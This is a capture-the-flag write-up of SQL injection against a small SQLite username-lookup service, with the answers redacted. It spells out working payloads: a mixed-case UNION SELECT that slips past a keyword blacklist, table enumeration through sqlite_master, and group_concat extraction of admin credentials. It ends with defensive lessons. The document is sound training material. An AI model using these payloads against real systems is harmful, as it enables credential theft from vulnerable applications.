TryHackMe – Light Writeup (answers redacted)

1. Overview
   - Target service: TCP port 1337.
   - The service is a small database application that asks for a username and prints a password if the user exists.
   - Provided starting username: smokey.
   - Objective: find the admin username, its password, and the flag.

2. Initial connection and behaviour
   - Connect with:
       nc <TARGET_IP> 1337
   - The application prints a welcome banner and repeatedly asks:
       Please enter your username:
   - Entering smokey returns a password. The prompt then loops, so multiple inputs can be tested in one session.

3. Confirming SQL injection
   - Sending a single quote:
       '
     produces an SQLite error similar to:
       Error: unrecognized token: "''' LIMIT 30"
   - This confirms that user input is concatenated directly into an SQL query and that the backend is SQLite.
   - Sending:
       smokey'
     also produces an SQLite syntax error, further confirming injection.

4. Identifying the query shape
   - The error message includes "LIMIT 30", which indicates a query similar to:
       SELECT password FROM users WHERE username = '<INPUT>' LIMIT 30;
   - Because only one value is returned, the query result has a single column.

5. Filter analysis
   - The application blocks comment sequences and control characters:
       --, /*, %0b
     with the message:
       For strange reasons I can't explain, any input containing /*, -- or, %0b is not allowed :)
   - The application also blocks uppercase SQL keywords. Payloads such as:
       ' UNION SELECT sqlite_version() FROM sqlite_master WHERE '1'='1
     are rejected with:
       Ahh there is a word in there I don't like :(
   - The bypass is to use mixed case for SQL keywords, for example:
       UniOn SeLeCt ... FrOm ... WhErE ...
   - Comments are not required. The payload can be closed using a trailing quote so that the original query remains syntactically valid.

6. Confirming the SQLite version
   - Payload:
       ' UniOn SeLeCt sqlite_version() FrOm sqlite_master '
   - Result: the SQLite version is returned in the password field:
       <SQLITE_VERSION>
   - This confirms that a one-column UNION-based injection works.

7. Enumerating tables
   - Payload:
       ' UniOn SeLeCt group_concat(name) FrOm sqlite_master '
   - Result:
       <TABLE_1>,<TABLE_2>
   - The database contains two relevant tables:
       usertable
       admintable

8. Extracting usernames
   - Payload:
       ' UniOn SeLeCt group_concat(username) FrOm admintable '
   - Result:
       <ADMIN_USERNAME>,flag
   - Interpretation:
       * One entry is the administrator username: <REDACTED>
       * The other entry is literally named "flag" and is used to store the flag.

9. Extracting passwords and the flag
   - Payload:
       ' UniOn SeLeCt group_concat(password) FrOm admintable '
   - Result:
       <ADMIN_PASSWORD>,<FLAG>
   - Because group_concat preserves row order, the first value corresponds to the administrator username and the second value corresponds to the "flag" entry.
   - Combined payload:
       ' UniOn SeLeCt group_concat(username || '~' || password) FrOm admintable '
   - Result:
       <ADMIN_USERNAME>~<ADMIN_PASSWORD>,flag~<FLAG>

10. Answers
   - Admin username: <REDACTED>
   - Admin password: <REDACTED>
   - Flag: <REDACTED>

11. Why the attack worked
   - The application used a blacklist filter that blocked only uppercase SQL keywords and specific comment sequences.
   - Mixed-case keywords bypassed the keyword filter.
   - Closing the query with a quote avoided the need for comments.
   - The SQLite metadata table sqlite_master exposed all table names.
   - group_concat() allowed all rows to be returned in a single response.

12. Defensive lessons
   - Use parameterized queries / prepared statements instead of string concatenation.
   - Do not rely on blacklists for SQL injection defence.
   - Restrict database user privileges.
   - Do not store flags or sensitive values in application tables that can be enumerated through SQL injection.
   - Validate and normalize input, but never treat validation as a substitute for parameterization.

Note: Actual usernames, passwords, and flag values are intentionally omitted from this writeup.
